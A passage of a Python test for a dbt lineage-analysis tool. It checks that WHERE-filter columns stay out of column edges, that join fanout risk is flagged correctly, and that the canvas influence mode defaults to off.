        "  c.customer_name,\n"
        "  sum(o.amount) as total_amount\n"
        "from {{ ref('orders') }} o\n"
        "left join {{ ref('dim_customers') }} c on o.customer_id = c.customer_id\n"
        "left join {{ ref('order_items') }} i on o.order_id = i.order_id\n"
        "where o.order_status = 'completed'\n"
        "group by o.order_id, c.customer_name\n"
    ))

    index = DbtIndex(DbtFiles(root), {})
    analyses = {
        key: analyze_file(index, res.path, index.read(res.path), "postgres", SchemaContext())
        for key, res in index.resources.items()
        if res.kind == "model" and res.path
    }
    graph = LineageGraph(index, analyses)

    fct_key = next(k for k, n in graph.nodes.items() if n.display_name == "fct_order_totals")
    # 1. column_edges MUST NOT be polluted by filter/join influence (order_status is only in WHERE, never projected!)
    assert not any(
        edge.source_col == "order_status" and edge.target_model == fct_key
        for edge in graph.column_edges
    ), "WHERE filter column leaked into value-origin column_edges!"

    # 2. Row/filter influences captured separately on graph.row_influences
    influences = getattr(graph, "row_influences", None)
    assert influences is not None, "LineageGraph must expose row_influences separately from column_edges"
    fct_inf = influences.get(fct_key, ())
    joins = [inf for inf in fct_inf if inf.kind == "join"]
    filters = [inf for inf in fct_inf if inf.kind == "filter"]
    aggs = [inf for inf in fct_inf if inf.kind == "aggregation"]

    assert filters and any("order_status" in f.detail.lower() for f in filters)
    assert aggs and any("group by" in a.detail.lower() for a in aggs)
    # Safe unique-key join to dim_customers must NOT be flagged as fanout_risk, while non-unique order_items MUST!
    dim_join = next((j for j in joins if "dim_customers" in j.relation.lower()), None)
    items_join = next((j for j in joins if "order_items" in j.relation.lower()), None)
    assert dim_join is not None and not dim_join.fanout_risk, "Unique-key LEFT JOIN should not trigger fanout false positive!"
    assert items_join is not None and items_join.fanout_risk, "Non-unique LEFT JOIN without uniqueness guarantee must flag fanout risk!"

    # 3. Canvas influence mode must default to OFF (strictly opt-in!)
    canvas = LineageCanvas()
    assert getattr(canvas, "influence_mode", None) is False
